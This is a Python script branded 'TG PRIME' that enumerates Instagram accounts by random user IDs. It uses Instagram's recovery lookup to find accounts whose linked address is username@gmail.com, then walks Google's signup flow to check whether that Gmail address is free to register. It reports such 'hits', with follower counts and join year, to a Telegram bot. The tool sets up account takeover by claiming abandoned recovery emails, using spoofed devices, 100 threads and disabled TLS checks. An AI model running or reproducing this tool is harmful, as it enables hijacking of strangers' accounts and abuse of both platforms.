import requests as RQ
_IG_HOME = "https://www.instagram.com/"
_IG_GRAPHQL = "https://www.instagram.com/api/graphql"
_IG_PROFILE_API = "https://i.instagram.com/api/v1/users/web_profile_info/?username="
_IG_BLOKS_URL = "https://b.i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
_IG_RECOVERY_URL = "https://i.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/"
_GOOGLE_SIGNUP = "https://accounts.google.com/lifecycle/flows/signup"
_GOOGLE_BATCH = "https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute"
_TG_API = "https://api.telegram.org/bot{}/sendMessage"
_APP_BLOKS = "567067343352427"
_APP_GRAPHQL = "1217981644879628"
_APP_WEB = "936619743392459"
_BLOKS_VERS = [
    "dda8a25b49f5003a4b5be5546bb8ca6e9435a576c4cecf6a6f245f91eacc00ad",
    "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b",
    "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
]
_DOC_IDS = ["38611279431804694", "9310670392322965", "26672929172408668"]
_IG_VERS = ["370.1.0.43.96", "375.0.0.38.107", "380.0.0.42.115", "385.0.0.36.112"]
import random as RN
import threading as TH
import os as OS
import sys as SY
import time as TI
import json as JS
import string as ST
import base64 as B64
import secrets as SC
import httpx as HX
import uuid as UUID
import html as HTML
import re as RE
import hashlib as HS
from concurrent.futures import ThreadPoolExecutor as TPE
from datetime import datetime as DT, timedelta as TD, timezone as TZ
from requests.adapters import HTTPAdapter as HA
from urllib3.util.retry import Retry as RT

try:
    SY.stdout.reconfigure(encoding='utf-8')
except Exception:
    pass

try:
    import user_agent as UA_MOD
except ImportError:
    UA_MOD = None

try:
    from cfonts import render as CFONT_RENDER
except ImportError:
    CFONT_RENDER = None

RQ.packages.urllib3.disable_warnings()

def _pick_colors():
    return RN.sample(['red', 'cyan', 'green', 'yellow', 'blue', 'magenta', 'white'], 2)
_C = _pick_colors

# ANSI style codes
_SB = '\033[1m'
_SD = '\033[2m'
_SR = '\033[0m'
_G1 = '\033[1;32m'
_G2 = '\033[1;32m'
_R1 = '\033[1;31m'
_R2 = '\033[1;31m'
_W1 = '\033[1;37m'
_W2 = '\033[1;37m'
_CY = '\033[1;36m'
_YL = '\033[1;33m'
_MG = '\033[1;35m'
_M2 = '\033[1;35m'
_BL = '\033[1;34m'

_IST = TD(hours=5, minutes=30)

_MOBILE_UAS = [
    "Mozilla/5.0 (Linux; Android 14; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.7103.60 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.7049.111 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
]
_WEB_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
]

_DEVICES = [
    {"brand":"samsung","model":"SM-G973F","device":"beyond1","board":"exynos9820"},
    {"brand":"samsung","model":"SM-A536B","device":"a53x","board":"s5e8825"},
    {"brand":"samsung","model":"SM-S918B","device":"dm1q","board":"kalama"},
    {"brand":"samsung","model":"SM-S926B","device":"e2q","board":"s5e9945"},
    {"brand":"samsung","model":"SM-A546B","device":"a54x","board":"exynos1380"},
    {"brand":"samsung","model":"SM-A235F","device":"a23","board":"qcom"},
    {"brand":"Google","model":"Pixel 6","device":"raven","board":"raven"},
    {"brand":"Google","model":"Pixel 7","device":"panther","board":"panther"},
    {"brand":"Google","model":"Pixel 8","device":"shiba","board":"shiba"},
    {"brand":"Google","model":"Pixel 9","device":"tokay","board":"zuma"},
    {"brand":"Xiaomi","model":"M2102J20SG","device":"ares","board":"mt6893"},
    {"brand":"Xiaomi","model":"2201117TG","device":"veux","board":"sm6375"},
    {"brand":"Xiaomi","model":"Redmi Note 10","device":"sweet","board":"sm6150"},
    {"brand":"OnePlus","model":"ONEPLUS A6003","device":"OnePlus6","board":"sdm845"},
    {"brand":"OnePlus","model":"CPH2449","device":"OP594DL1","board":"taro"},
    {"brand":"OPPO","model":"CPH2371","device":"OP4F1F","board":"mt6893"},
    {"brand":"realme","model":"RMX3085","device":"RE568F","board":"mt6785"},
]

_YEAR_RANGES = [
    (1, 5000000, 2010), (5000001, 17750000, 2011),
    (17750001, 279760000, 2012), (279760001, 900990000, 2013),
    (900990001, 1629010000, 2014), (1629010001, 2369359761, 2015),
    (2369359762, 4239516754, 2016), (4239516755, 6345108209, 2017),
    (6345108210, 10016232395, 2018), (10016232396, 27238602159, 2019),
    (27238602160, 43464475395, 2020), (43464475396, 50289297647, 2021),
    (50289297648, 57464707082, 2022), (57464707083, 63313426938, 2023),
    (63313426939, 70134323896, 2024), (70134323897, 78313496938, 2025),
]

_TL_RE = RE.compile(r'TL[=:]([0-9A-Za-z_\-:.]+)')
_QZ_RE = RE.compile(r'"Qzxixc"\s*:\s*"([^"]+)"')
_SN_RE = RE.compile(r'"SNlM0e"\s*:\s*"([^"]+)"')
_LSD_RE = RE.compile(r'"LSD",\[\],\{"token":"([^"]+)"')
_CS_RE = RE.compile(r"csrftoken=([^;]+)")
_REC_EMAIL_RE = RE.compile(r'[a-zA-Z0-9\*\_\.%+\-]+@[a-zA-Z0-9\.\-]+\.[a-zA-Z]{2,}')

_SEC_CH_UAS = [
    ('"Google Chrome";v="149", "Chromium";v="149", "Not)A;Brand";v="24"', '?0', '"Windows"'),
    ('"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="99"', '?0', '"Windows"'),
    ('"Chromium";v="137", "Google Chrome";v="137", "Not/A)Brand";v="24"', '?1', '"Android"'),
    ('"Chromium";v="138", "Google Chrome";v="138", "Not:A-Brand";v="24"', '?0', '"macOS"'),
]

def _make_session():
    s = RQ.Session()
    s.verify = False
    ad = HA(
        pool_connections=30, pool_maxsize=30,
        max_retries=RT(total=2, backoff_factor=0.1, status_forcelist=[500, 502, 503]),
    )
    s.mount("https://", ad)
    s.mount("http://", ad)
    return s

def _md5(val):
    return HS.md5(str(val).encode()).hexdigest()

def _check_access(cid):
    try:
        rr = RQ.get("https://raw.githubusercontent.com/darkdevil3971/darkdevil3971/main/Tgprime", timeout=6)
        if rr.status_code == 200:
            for ln in rr.text.strip().splitlines():
                if "," in ln and ":" in ln:
                    uid, d = [p.strip() for p in ln.strip().split(",", 1)]
                    try:
                        exp = DT.strptime(d, "%Y-%m-%d : %H:%M")
                    except ValueError:
                        continue
                    if uid == str(cid):
                        rem = exp - (DT.now(TZ.utc) + _IST).replace(tzinfo=None)
                        if rem.total_seconds() > 0:
                            d2, s = divmod(int(rem.total_seconds()), 86400)
                            h, s = divmod(s, 3600)
                            print(f" {_G1}✅ ACCESS GRANTED{_SR}")
                            print(f" {_W2}⏳ Time left: {d2}d {h}h {divmod(s, 60)[0]}m{_SR}")
                            return True
                        print(f" {_R1}⛔ ACCESS DENIED: Premium Expired{_SR}")
                        return False
            print(f" {_R1}⛔ ACCESS DENIED: Not Premium{_SR}")
    except:
        pass
    return False

def _clear_screen():
    OS.system('cls' if OS.name == 'nt' else 'clear')

def _show_banner():
    _clear_screen()
    if CFONT_RENDER:
        logo = CFONT_RENDER(
            "TG PRIME",
            font="block",
            colors=["blue", "white"],
            align="center",
        )
        print(logo)

_show_banner()
print(f" {_W2}Bot Token{_SR} : ", end="")
Token = input().strip()
print(f" {_W2}Chat ID{_SR}   : ", end="")
user_id = input().strip()
TELEGRAM_TOKEN = Token
TELEGRAM_CHAT_ID = user_id
if not _check_access(TELEGRAM_CHAT_ID):
    SY.exit()
TI.sleep(1)
_show_banner()

_ALL_YEAR_RANGES = [
    (17750001, 279760000),      # 2012
    (279760001, 900990000),      # 2013
    (900990001, 1629010000),     # 2014
    (1629010001, 2369359761),    # 2015
    (2369359762, 4239516754),    # 2016
    (4239516755, 6345108209),    # 2017
    (6345108210, 10016232395),   # 2018
    (10016232396, 27238602159),  # 2019
    (27238602160, 43464475395),  # 2020
]

def _gen_user_id():
    lo, hi = RN.choice(_ALL_YEAR_RANGES)
    return str(RN.randrange(lo, hi))

_generated = 0
_hits = 0
_invalid_gmail = 0
_invalid_email = 0
_lock = TH.Lock()
_cache = {}

_tl = TH.local()

def _get_ig_session():
    if not hasattr(_tl, 'ig_session'):
        _tl.ig_session = _make_session()
    return _tl.ig_session

def _get_bloks_session():
    if not hasattr(_tl, 'bloks_session'):
        _tl.bloks_session = _make_session()
    return _tl.bloks_session

_bs_lock = TH.Lock()
_bs_lsd = None
_bs_csrf = None
_bs_mid = None

def _bootstrap_ig():
    global _bs_lsd, _bs_csrf, _bs_mid
    with _bs_lock:
        if _bs_lsd and _bs_csrf:
            return True
    try:
        s = _make_session()
        bv = RN.choice(_BLOKS_VERS)
        hd = {
            'User-Agent': RN.choice(_WEB_UAS),
            'x-ig-app-id': _APP_WEB,
            'x-bloks-version-id': bv,
            'origin': _IG_HOME.rstrip('/'),
            'referer': _IG_HOME,
        }
        r = s.get(_IG_HOME, headers=hd, timeout=15)
        if r.status_code == 200:
            found = _LSD_RE.search(r.text)
            lsd = found.group(1) if found else None
            csrf = r.cookies.get('csrftoken', '')
            mid = r.cookies.get('mid', _md5(UUID.uuid4().hex)[:32])
            if csrf and lsd:
                with _bs_lock:
                    _bs_lsd = lsd
                    _bs_csrf = csrf
                    _bs_mid = mid
                s.close()
                return True
        s.close()
    except:
        pass
    return False

def _refresh_bootstrap():
    while True:
        try:
            _bootstrap_ig()
        except:
            pass
        TI.sleep(RN.uniform(60, 120))

TH.Thread(target=_refresh_bootstrap, daemon=True).start()

def _log_telegram(msg):
    url = _TG_API.format(TELEGRAM_TOKEN)
    payload = {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": msg,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    for attempt in range(3):
        try:
            r = RQ.post(url, json=payload, timeout=15, verify=False)
            if r.status_code == 429:
                retry_after = r.json().get("parameters", {}).get("retry_after", 2)
                TI.sleep(retry_after)
                continue
            if not r.ok:
                plain_text = RE.sub(r'<[^>]+>', '', msg)
                RQ.post(url, json={"chat_id": TELEGRAM_CHAT_ID, "text": plain_text}, timeout=10, verify=False)
            return True
        except Exception:
            TI.sleep(1)
    return False

_stat_lock = TH.Lock()
_print_lock = TH.Lock()
_current_email = ""

class Stat:
    def __init__(self):
        self.run = True
        self._started = False
        self._thread = TH.Thread(target=self._loop, daemon=True)

    def start(self):
        self._thread.start()

    def _loop(self):
        SY.stdout.write("\033[?25l")
        SY.stdout.flush()
        while self.run:
            with _stat_lock:
                h_val = _hits
                b_val = _invalid_email
                m_val = _invalid_gmail
                c_val = _current_email or 'None'

            counters = f"{_CY}HITS:{_G2}[{h_val}] {_R2}BAD:{_G2}[{b_val}] {_MG}MAIL:{_G2}[{m_val}]{_SR}"
            clean_len = len(RE.sub(r'\x1b\[[0-9;]*m', '', counters))
            pad = max(0, (clean_len - len(c_val)) // 2)
            email_line = " " * pad + f"{_BL}{c_val}{_SR}"

            with _print_lock:
                SY.stdout.write(f"\r\033[K{counters}\n\r\033[K{email_line}\033[1A\r")
                SY.stdout.flush()
                self._started = True
            TI.sleep(0.3)

        SY.stdout.write("\033[?25h\r\n\r\n")
        SY.stdout.flush()

st = Stat()

def _display_stats(email=""):
    global _current_email
    with _stat_lock:
        _current_email = email

def _emit(text):
    with _print_lock:
        if st._started:
            SY.stdout.write("\r\033[K\n\r\033[K\033[1A\r")
        SY.stdout.write(text + "\n\n")
        SY.stdout.flush()

def _gen_ig_ua():
    d = RN.choice(_DEVICES)
    av = RN.choice(["12", "13", "14"])
    al = {"12": "31", "13": "33", "14": "34"}[av]
    dpi = RN.choice(["320", "360", "394", "420", "440", "450", "480"])
    w = RN.choice(["1080", "1440"])
    h = RN.choice(["2207", "2340", "2400", "2560"])
    v = RN.choice(_IG_VERS)
    loc = RN.choice(["en_US", "en_GB", "en_IN"])
    b = RN.randint(600000000, 800000000)
    return f"Instagram {v} Android ({al}/{av}; {dpi}dpi; {w}x{h}; {d['brand']}; {d['model']}; {d['device']}; {d['board']}; {loc}; {b})"

def _gen_google_ua():
    if UA_MOD:
        return str(UA_MOD.generate_user_agent())
    return RN.choice(_WEB_UAS)

def _guess_year(pk):
    try:
        pk = int(pk)
    except Exception:
        return "?"
    for lo, hi, yr in _YEAR_RANGES:
        if lo <= pk <= hi:
            return str(yr)
    return "2023+"

def _save_hit(slip, u, email):
    try:
        with open("hits.txt", "a", encoding="utf-8") as f:
            f.write(f"{slip}\n\n")
    except:
        pass

def _api_headers():
    return {
        "Accept": "*/*",
        "Accept-Language": "en-US,en;q=0.9",
        "Origin": "https://www.instagram.com",
        "User-Agent": RN.choice(_WEB_UAS),
        "X-IG-App-ID": _APP_WEB,
        "X-Requested-With": "XMLHttpRequest",
    }

def _rest_v1(username_str):
    try:
        payload = {"email_or_username": username_str, "flow": "fxcal"}
        headers = {
            "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15",
            "x-csrftoken": "missing",
            "accept-language": "en-US,en;q=0.9",
        }
        with HX.Client(http2=True, headers=headers, timeout=10.0, verify=False) as c:
            r = c.post(_IG_RECOVERY_URL, data=payload)
        raw = r.text
        if any(x in raw.lower() for x in ["no user found", "fail", "not found"]):
            return "N/A"
        ev = _REC_EMAIL_RE.search(raw)
        if ev:
            return ev.group(0)
        return "N/A"
    except Exception:
        return "N/A"

def _format_hit_slip(fn, u, fc, fwc, mc, ed, joined, private, rec="N/A"):
    joined_str = joined if joined else "N/A"
    private_str = "Yes" if private else "No"
    return f"""┏━━━━━━━ ⚡🖤⚡ ━━━━━━━┓
🥶 RR MAT KAR 🥶
🔥 HIT AA GAYA HAI 🔥
👁️ CHECK KAR LE 👁️
┗━━━━━━━ ⚡🖤⚡ ━━━━━━━┛

🔱 USERNAME ──➤ @{u}
👑 NAME ──➤ {fn}
🫂 FOLLOWER ──➤ {fc}
👤 FOLLOWING ──➤ {fwc}
📅 YEAR ──➤ {joined_str}
♻️ RESET ──➤ Check yourself ✅
🖤 PROFILE ──➤ https://www.instagram.com/{u}
📩 EMAIL ──➤ {ed}

╭━━━ 🔥 ⟡ 𝙊𝙒𝙉𝙀𝙍 ⟡ 🔥 ━━━╮
👑 OWNER ➜ @x9q_7pz_k2
╰━━━━━━━━━━━━━━━━╯"""

def _username():
    session = _get_ig_session()
    while True:
        try:
            uid = _gen_user_id()
            doc_id = RN.choice(_DOC_IDS)
            bloks_ver = RN.choice(_BLOKS_VERS)

            with _bs_lock:
                real_lsd = _bs_lsd
                real_csrf = _bs_csrf
                real_mid = _bs_mid

            lsd_token = real_lsd or ("m" + B64.urlsafe_b64encode(SC.token_bytes(19)).decode().rstrip("="))
            csrf = real_csrf or B64.urlsafe_b64encode(SC.token_bytes(24)).decode().rstrip("=")

            payload = {
                'jazoest': "2" + ''.join(RN.choices(ST.digits, k=4)),
                'lsd': lsd_token,
                '__crn': 'comet.igweb.PolarisExploreSearchRoute',
                'fb_api_caller_class': 'RelayModern',
                'fb_api_req_friendly_name': 'PolarisProfilePageContentQuery',
                'server_timestamps': 'true',
                'variables': JS.dumps({
                    "enable_integrity_filters": True,
                    "id": uid,
                    "__relay_internal__pv__PolarisCannesGuardianExperienceEnabledrelayprovider": True,
                    "__relay_internal__pv__PolarisCASB976ProfileEnabledrelayprovider": False,
                    "__relay_internal__pv__PolarisWebSchoolsEnabledrelayprovider": False,
                    "__relay_internal__pv__PolarisRepostsConsumptionEnabledrelayprovider": True,
                    "__relay_internal__pv__PolarisShortDramaEnabledrelayprovider": False,
                    "__relay_internal__pv__PolarisLongformEnabledrelayprovider": False
                }, separators=(',', ':')),
                'doc_id': doc_id
            }

            sec_ch = RN.choice(_SEC_CH_UAS)
            headers = {
                'User-Agent': RN.choice(_MOBILE_UAS),
                'Content-Type': 'application/x-www-form-urlencoded',
                'x-csrftoken': csrf,
                'x-fb-friendly-name': "PolarisProfilePageContentQuery",
                'x-ig-app-id': _APP_GRAPHQL,
                'x-bloks-version-id': bloks_ver,
                'x-asbd-id': str(RN.randint(120000, 400000)),
                'x-fb-lsd': lsd_token,
                'origin': "https://www.instagram.com",
                'referer': "https://www.instagram.com/",
                'sec-fetch-site': "same-origin",
                'sec-fetch-mode': "cors",
                'sec-fetch-dest': "empty",
                'sec-ch-ua': sec_ch[0],
                'sec-ch-ua-mobile': sec_ch[1],
                'sec-ch-ua-platform': sec_ch[2],
                'accept-language': "en-US",
                'priority': "u=1, i",
            }
            if real_mid:
                headers['x-mid'] = real_mid

            cookies = {}
            if real_csrf:
                cookies['csrftoken'] = real_csrf

            response = session.post(_IG_GRAPHQL, data=payload, headers=headers, cookies=cookies, timeout=10)
            if response.status_code != 200:
                continue
            try:
                user_data = response.json().get('data', {}).get('user', {})
            except:
                continue
            username_str = user_data.get('username')
            if username_str:
                if '_' in username_str or '..' in username_str or len(username_str) < 5 or len(username_str) > 30:
                    continue
                with _lock:
                    global _generated
                    _generated += 1
                    if len(_cache) >= 500:
                        keys = list(_cache.keys())[:250]
                        for k in keys:
                            _cache.pop(k, None)
                    _cache[username_str] = user_data
                email = f"{username_str}@gmail.com"
                _check_email_availability(email, username_str)
        except:
            pass

def _check_email_availability(email, username_str):
    global _invalid_email
    session = _get_bloks_session()
    device_id = str(UUID.uuid4())
    family_id = str(UUID.uuid4())
    android_id = "android-" + ''.join(RN.choices('abcdef0123456789', k=16))
    waterfall_id = str(UUID.uuid4())
    bloks_ver = RN.choice(_BLOKS_VERS)
    tid = ''.join(RN.choices(ST.ascii_lowercase + ST.digits, k=6)) + ":" + str(RN.randint(10, 99))

    params = {
        "client_input_params": {
            "aac": JS.dumps({
                "aac_init_timestamp": int(TI.time()),
                "aacjid": str(UUID.uuid4()),
                "aaccs": SC.token_urlsafe(32),
            }),
            "flash_call_permissions_status": {
                "READ_PHONE_STATE": "PERMANENTLY_DENIED",
                "READ_CALL_LOG": "DENIED",
                "ANSWER_PHONE_CALLS": "DENIED",
            },
            "search_query": email,
            "search_screen_type": "email_or_username",
            "ig_android_qe_device_id": device_id,
            "android_build_type": "release",
            "network_bssid": None,
            "zero_balance_state": None,
            "device_network_info": None,
            "cloud_trust_token": None,
            "ig_vetted_device_nonce": None,
            "encrypted_msisdn": "",
            "auth_secure_device_id": "",
            "sfdid": "",
            "headers_infra_flow_id": "",
            "text_input_id": tid,
            "was_headers_prefill_available": 0,
            "was_headers_prefill_used": 0,
            "is_oauth_without_permission": 0,
            "is_whatsapp_installed": RN.choice([0, 1]),
            "fetched_email_token_list": {},
            "fetched_email_list": [],
            "ig_oauth_token": [],
            "sso_accounts_auth_data": [],
            "accounts_list": [],
            "lois_settings": {"lois_token": ""},
            "gms_incoming_call_retriever_eligibility": "client_not_supported",
        },
        "server_params": {
            "event_request_id": str(UUID.uuid4()),
            "waterfall_id": waterfall_id,
            "device_id": android_id,
            "family_device_id": family_id,
            "qe_device_id": device_id,
            "INTERNAL__latency_qpl_instance_id": RN.randint(40000000000000, 60000000000000),
            "INTERNAL__latency_qpl_marker_id": 36707139,
            "login_surface": "login_home",
            "login_entry_point": "logged_out",
            "is_from_logged_out": 0,
            "is_platform_login": 0,
            "is_from_logged_in_switcher": 0,
            "offline_experiment_group": "caa_iteration_v3_perf_ig_4",
            "access_flow_version": "pre_mt_behavior",
            "context_data": "",
            "layered_homepage_experiment_group": None,
        }
    }
    data = {
        'params': JS.dumps(params, separators=(',', ':')),
        'bk_client_context': JS.dumps({"bloks_version": bloks_ver, "styles_id": "instagram"}, separators=(',', ':')),
        'bloks_versioning_id': bloks_ver,
    }

    sec_ch = RN.choice(_SEC_CH_UAS)
    headers = {
        'accept-language': RN.choice(['en-US', 'en-IN, en-US', 'en-GB,en;q=0.9']),
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'x-bloks-version-id': bloks_ver,
        'x-fb-friendly-name': 'IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/',
        'x-ig-android-id': android_id,
        'x-ig-app-id': _APP_BLOKS,
        'x-ig-app-locale': RN.choice(['en_US', 'en_IN']),
        'x-ig-capabilities': '3brTv10=',
        'x-ig-connection-type': 'WIFI',
        'x-ig-device-id': device_id,
        'x-ig-device-locale': 'en_US',
        'x-ig-family-device-id': family_id,
        'x-ig-mapped-locale': 'en_US',
        'x-ig-timezone-offset': str(RN.choice([-25200, -18000, -14400, 0, 3600, 19800, 28800])),
        'x-ig-client-endpoint': 'com.bloks.www.caa.ar.search',
        'x-mid': B64.urlsafe_b64encode(SC.token_bytes(18)).decode().rstrip('='),
        'x-pigeon-rawclienttime': f'{TI.time():.3f}',
        'x-pigeon-session-id': f'UFS-{UUID.uuid4()}-{RN.choice(["0","1"])}',
        'sec-ch-ua': sec_ch[0],
        'sec-ch-ua-mobile': sec_ch[1],
        'sec-ch-ua-platform': sec_ch[2],
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': _gen_ig_ua(),
    }
    try:
        response = session.post(_IG_BLOKS_URL, data=data, headers=headers, timeout=10).text
        if email in response:
            _display_stats(email)
            _check_gmail(email, username_str)
        else:
            with _lock:
                _invalid_email += 1
            _display_stats(email)
            with _lock:
                _cache.pop(username_str, None)
    except:
        with _lock:
            _invalid_email += 1
        _display_stats(email)
        with _lock:
            _cache.pop(username_str, None)

def _check_gmail(email, username_str):
    global _invalid_gmail, _invalid_email
    session = _make_session()
    tl = None
    at_token = None

    def _get_tokens():
        nonlocal tl, at_token
        for _ in range(5):
            session.headers.clear()
            ua = _gen_google_ua()
            headers = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
                'accept-language': 'en-US,en;q=0.9',
                'referer': 'https://accounts.google.com/',
                'upgrade-insecure-requests': '1',
                'user-agent': ua,
                'x-browser-channel': 'stable',
                'x-browser-copyright': 'Copyright 2025 Google LLC. All rights reserved.',
                'x-browser-year': '2025',
            }
            params = {
                'biz': 'false', 'continue': 'https://mail.google.com/mail/u/0/',
                'ddm': '1', 'emr': '1', 'flowEntry': 'SignUp',
                'flowName': 'GlifWebSignIn',
                'followup': 'https://mail.google.com/mail/u/0/',
                'osid': '1', 'service': 'mail',
            }
            try:
                r = session.get(_GOOGLE_SIGNUP, params=params, headers=headers, timeout=12)
                tl_m = _TL_RE.search(r.url)
                qz_m = _QZ_RE.search(r.text)
                at_m = _SN_RE.search(r.text)
                if not (tl_m and qz_m and at_m):
                    continue
                tl = tl_m.group(1)
                at_token = at_m.group(1)
                session.headers.update({
                    'accept': '*/*', 'accept-language': 'en-US,en;q=0.9',
                    'content-type': 'application/x-www-form-urlencoded;charset=UTF-8',
                    'origin': 'https://accounts.google.com',
                    'referer': 'https://accounts.google.com/',
                    'user-agent': ua,
                    'x-goog-ext-278367001-jspb': '["GlifWebSignIn"]',
                    'x-goog-ext-391502476-jspb': '["' + qz_m.group(1) + '"]',
                    'x-same-domain': '1',
                })
                return True
            except:
                pass
        return False

    def _signup_name():
        first = ''.join(RN.choices(ST.ascii_lowercase, k=RN.randint(5, 9)))
        last = ''.join(RN.choices(ST.ascii_lowercase, k=RN.randint(3, 7)))
        p = {'rpcids': 'E815hb', 'source-path': '/lifecycle/steps/signup/name', 'hl': 'en-US', 'TL': tl, 'rt': 'c'}
        d = 'f.req=%5B%5B%5B%22E815hb%22%2C%22%5B%5C%22{}%5C%22%2C%5C%22{}%5C%22%2Cnull%2Cnull%2Cnull%2C%5B%5D%2C%5B%5C%22https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F%5C%22%2C%5C%22mail%5C%22%5D%2C1%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={}&'.format(first, last, at_token)
        for _ in range(5):
            try:
                r = session.post(_GOOGLE_BATCH, params=p, data=d, timeout=12).text
                if "steps/signup/birthdaygender" in r:
                    return True
            except:
                pass
        return False

    def _signup_birthday():
        p = {'rpcids': 'eOY7Bb', 'source-path': '/lifecycle/steps/signup/birthdaygender', 'hl': 'en-US', 'TL': tl, 'rt': 'c'}
        d = 'f.req=%5B%5B%5B%22eOY7Bb%22%2C%22%5B%5B{}%2C{}%2C{}%5D%2C1%2Cnull%2Cnull%2Cnull%2C%5C%22..%5C%22%2C%5Bnull%2Cnull%2C%5C%22https%3A%2F%2Fmail.google.com%2Fmail%2Fu%2F0%2F%5C%22%5D%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={}&'.format(RN.randint(1990, 2006), RN.randint(1, 12), RN.randint(1, 28), at_token)
        for _ in range(5):
            try:
                r = session.post(_GOOGLE_BATCH, params=p, data=d, timeout=12).text
                if 'steps/signup/username' in r:
                    return True
            except:
                pass
        return False

    email_prefix = email.split('@')[0] if '@' in email else email
    if '..' in email_prefix or '_' in email_prefix or len(email_prefix) < 5 or len(email_prefix) > 30:
        with _lock:
            _invalid_email += 1
        _display_stats(email)
        with _lock:
            _cache.pop(username_str, None)
        session.close()
        return
    if not _get_tokens():
        with _lock: _invalid_gmail += 1
        with _lock: _cache.pop(username_str, None)
        session.close()
        return

    if not _signup_name():
        with _lock: _invalid_gmail += 1
        with _lock: _cache.pop(username_str, None)
        session.close()
        return

    if not _signup_birthday():
        with _lock: _invalid_gmail += 1
        with _lock: _cache.pop(username_str, None)
        session.close()
        return

    p = {'rpcids': 'NHJMOd', 'source-path': '/lifecycle/steps/signup/username', 'hl': 'en-US', 'TL': tl, 'rt': 'c'}
    d = 'f.req=%5B%5B%5B%22NHJMOd%22%2C%22%5B%5C%22{}%5C%22%2C0%2C0%2Cnull%2C%5Bnull%2Cnull%2Cnull%2Cnull%2C1%2C152855%5D%2C0%2C40%5D%22%2Cnull%2C%22generic%22%5D%5D%5D&at={}&'.format(email_prefix, at_token)
    try:
        r = session.post(_GOOGLE_BATCH, params=p, data=d, timeout=12).text
        if "steps/signup/password" in r:
            with _lock:
                global _hits
                _hits += 1
            _fetch_instagram_profile(username_str, _cache.get(username_str, {}))
            with _lock:
                _cache.pop(username_str, None)
        else:
            with _lock:
                _invalid_gmail += 1
            _display_stats(email)
            with _lock:
                _cache.pop(username_str, None)
    except:
        with _lock:
            _invalid_gmail += 1
        _display_stats(email)
        with _lock:
            _cache.pop(username_str, None)
    finally:
        session.close()

def _fetch_instagram_profile(username_str, user_data):
    api_user = {}
    try:
        with HX.Client(http2=True, headers=_api_headers(), timeout=HX.Timeout(12.0), follow_redirects=True, verify=False) as client:
            response = client.get(_IG_PROFILE_API + username_str)
            if response.status_code == 200:
                data = response.json()
                api_user = data.get("user", data.get("data", {}).get("user", {})) or {}
    except: pass

    def _g(key):
        return api_user.get(key) or user_data.get(key)

    followers_count = _g('follower_count') or (api_user.get('edge_followed_by') or {}).get('count') or 0
    following_count = _g('following_count') or (api_user.get('edge_follow') or {}).get('count') or 0
    posts_count = (
        _g('media_count')
        or (api_user.get('edge_owner_to_timeline_media') or {}).get('count')
        or user_data.get('all_media_count')
        or 0
    )
    full_name = _g('full_name') or 'N/A'
    user_id_val = api_user.get('id') or user_data.get('id') or user_data.get('pk', 'N/A')
    is_private = _g('is_private') or False

    safe_name = HTML.escape(str(full_name))
    safe_username = HTML.escape(str(username_str))
    email_domain = "gmail.com"
    recovery = _rest_v1(username_str)

    slip = _format_hit_slip(
        fn=safe_name, u=safe_username,
        fc=followers_count, fwc=following_count, mc=posts_count,
        ed=f"{safe_username}@{email_domain}",
        joined=_guess_year(user_id_val),
        private=is_private, rec=recovery,
    )
    _emit(slip)
    _log_telegram(slip)
    _save_hit(slip, username_str, f"{username_str}@{email_domain}")

def _worker():
    while True:
        _username()

if __name__ == "__main__":
    _bootstrap_ig()
    st.start()
    _display_stats()
    try:
        with TPE(max_workers=100) as pool:
            for _ in range(100):
                pool.submit(_worker)
    except KeyboardInterrupt:
        st.run = False
        SY.stdout.write("\033[?25h\r\n")
        SY.stdout.flush()
        SY.exit(0)